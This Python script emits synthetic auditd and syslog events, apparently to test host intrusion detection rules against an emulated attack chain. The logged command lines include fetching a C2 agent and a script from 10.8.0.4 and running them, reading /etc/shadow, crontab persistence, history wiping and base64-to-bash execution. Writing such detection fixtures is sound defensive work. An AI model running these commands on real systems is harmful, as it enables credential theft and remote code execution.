import json
n = [100]
def hx(s): return s.encode().hex().upper()
def arg(a):
    # auditd : argument entre guillemets s'il est "simple", sinon hexadécimal
    return ('"%s"' % a) if all(0x21 <= ord(c) <= 0x7e and c != '"' for c in a) and a else hx(a)
def execve(name, args, exe=None, auid=1000, uid=1000, key="cti_exec", sleep=None):
    n[0] += 1; i = n[0]; ts = "1797640%03d.%03d" % (i, i)
    exe = exe or "/usr/bin/" + args[0].split("/")[-1]
    comm = exe.split("/")[-1][:15]
    sc = ('type=SYSCALL msg=audit(%s:%d): arch=c000003e syscall=59 success=yes exit=0 a0=55d1 a1=55d2 a2=55d3 a3=0 items=2 ppid=%d pid=%d '
          'auid=%d uid=%d gid=%d euid=%d suid=%d fsuid=%d egid=%d sgid=%d fsgid=%d tty=(none) ses=3 comm="%s" exe="%s" subj=unconfined key="%s"'
          % (ts, i, 4000 + i, 5000 + i, auid, uid, uid, uid, uid, uid, uid, uid, uid, comm, exe, key))
    ev = ' type=EXECVE msg=audit(%s:%d): argc=%d %s' % (ts, i, len(args), " ".join("a%d=%s" % (k, arg(a)) for k, a in enumerate(args)))
    cwd = ' type=CWD msg=audit(%s:%d): cwd="/home/kali"' % (ts, i)
    path = ' type=PATH msg=audit(%s:%d): item=0 name="%s" inode=1234 dev=08:01 mode=0100755 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0' % (ts, i, exe)
    pt = ' type=PROCTITLE msg=audit(%s:%d): proctitle=%s' % (ts, i, hx("\0".join(args)))
    e = {"name": name, "log_format": "audit", "location": "/var/log/audit/audit.log", "event": sc + ev + cwd + path + pt, "agent": ["003", "linux-ids"]}
    if sleep: e["sleep"] = sleep
    return e
def fileop(name, path, exe, syscall, a1="80000", a2="0", key="cti_shadow", auid=1000, uid=0, success="yes"):
    n[0] += 1; i = n[0]; ts = "1797640%03d.%03d" % (i, i)
    comm = exe.split("/")[-1][:15]
    sc = ('type=SYSCALL msg=audit(%s:%d): arch=c000003e syscall=%d success=%s exit=3 a0=ffffff9c a1=%s a2=%s a3=1b6 items=2 ppid=%d pid=%d '
          'auid=%d uid=%d gid=%d euid=%d suid=%d fsuid=%d egid=%d sgid=%d fsgid=%d tty=pts0 ses=3 comm="%s" exe="%s" subj=unconfined key="%s"'
          % (ts, i, syscall, success, a1, a2, 4000 + i, 5000 + i, auid, uid, uid, uid, uid, uid, uid, uid, uid, comm, exe, key))
    cwd = ' type=CWD msg=audit(%s:%d): cwd="/home/kali"' % (ts, i)
    d = "/".join(path.split("/")[:-1]) or "/"
    p0 = ' type=PATH msg=audit(%s:%d): item=0 name="%s/" inode=100 dev=08:01 mode=040755 ouid=0 ogid=0 rdev=00:00 nametype=PARENT cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0' % (ts, i, d)
    p1 = ' type=PATH msg=audit(%s:%d): item=1 name="%s" inode=200 dev=08:01 mode=0100640 ouid=0 ogid=42 rdev=00:00 nametype=NORMAL cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0' % (ts, i, path)
    return {"name": name, "log_format": "audit", "location": "/var/log/audit/audit.log", "event": sc + cwd + p0 + p1, "agent": ["003", "linux-ids"]}
def syslog(name, line, loc="journald"):
    return {"name": name, "log_format": "syslog", "location": loc, "event": line, "agent": ["003", "linux-ids"]}
S = "http://10.8.0.4:8888"
ev = [
 execve("deploy sandcat (curl)", ["curl", "-s", "-X", "POST", "-H", "file:sandcat.go", "-H", "platform:linux", S + "/file/download"]),
 execve("1 cut /etc/passwd", ["cut", "-d:", "-f1", "/etc/passwd"]),
 execve("2 env", ["env"]),
 execve("3 find -perm -4000", ["find", "/usr/bin", "-perm", "-4000"]),
 execve("4 sudo cat /etc/shadow (sudo)", ["sudo", "cat", "/etc/shadow"]),
 syslog("4 sudo journald", "Dec 19 10:00:10 kali sudo[5123]:     kali : TTY=pts/0 ; PWD=/home/kali ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow"),
 execve("4 cat /etc/shadow (cat)", ["cat", "/etc/shadow"], uid=0),
 fileop("4 openat shadow par cat", "/etc/shadow", "/usr/bin/cat", 257),
 fileop("4 openat shadow par sudo (legit)", "/etc/shadow", "/usr/bin/sudo", 257),
 fileop("4 openat shadow par sshd (legit)", "/etc/shadow", "/usr/sbin/sshd", 257, auid=4294967295),
 execve("5 crontab -l", ["crontab", "-l"]),
 execve("5 crontab -", ["crontab", "-"]),
 fileop("5 rename crontab", "/var/spool/cron/crontabs/kali", "/usr/bin/crontab", 82, a1="5603", a2="0", key="cti_cron"),
 syslog("5 cron REPLACE journald", "Dec 19 10:00:20 kali crontab[5130]: (kali) REPLACE (kali)"),
 fileop("6 > .bash_history (O_TRUNC)", "/home/kali/.bash_history", "/usr/bin/dash", 257, a1="55e0", a2="241", key="cti_histclear"),
 fileop("6 bash append (legit)", "/home/kali/.bash_history", "/usr/bin/bash", 257, a1="55e0", a2="441", key="cti_histclear"),
 execve("7 base64 -w 0 (encode)", ["base64", "-w", "0"]),
 execve("7 base64 -d", ["base64", "-d"]),
 execve("7 /bin/bash (stdin)", ["/bin/bash"], exe="/usr/bin/bash"),
 execve("8 curl -A HttpBrowser", ["curl", "-s", "-A", "HttpBrowser/1.0", "-m3", "http://10.8.0.4:8000"]),
 execve("8 curl -A Wget/1.9 (hex)", ["curl", "-s", "-A", "Wget/1.9+cvs-stable (Red Hat modified)", "-m3", "http://10.8.0.4:8000"]),
 execve("9 curl -sO testfile.sh", ["curl", "-sO", "http://10.8.0.4:8000/testfile.sh"]),
 execve("9 chmod +x", ["chmod", "+x", "testfile.sh"]),
 execve("9 bash testfile.sh", ["bash", "testfile.sh"]),
 execve("bruit : ls -la", ["ls", "-la"]),
 execve("bruit : curl https (sans -o)", ["curl", "-s", "https://example.org"]),
]
for e in ev: print(json.dumps(e))
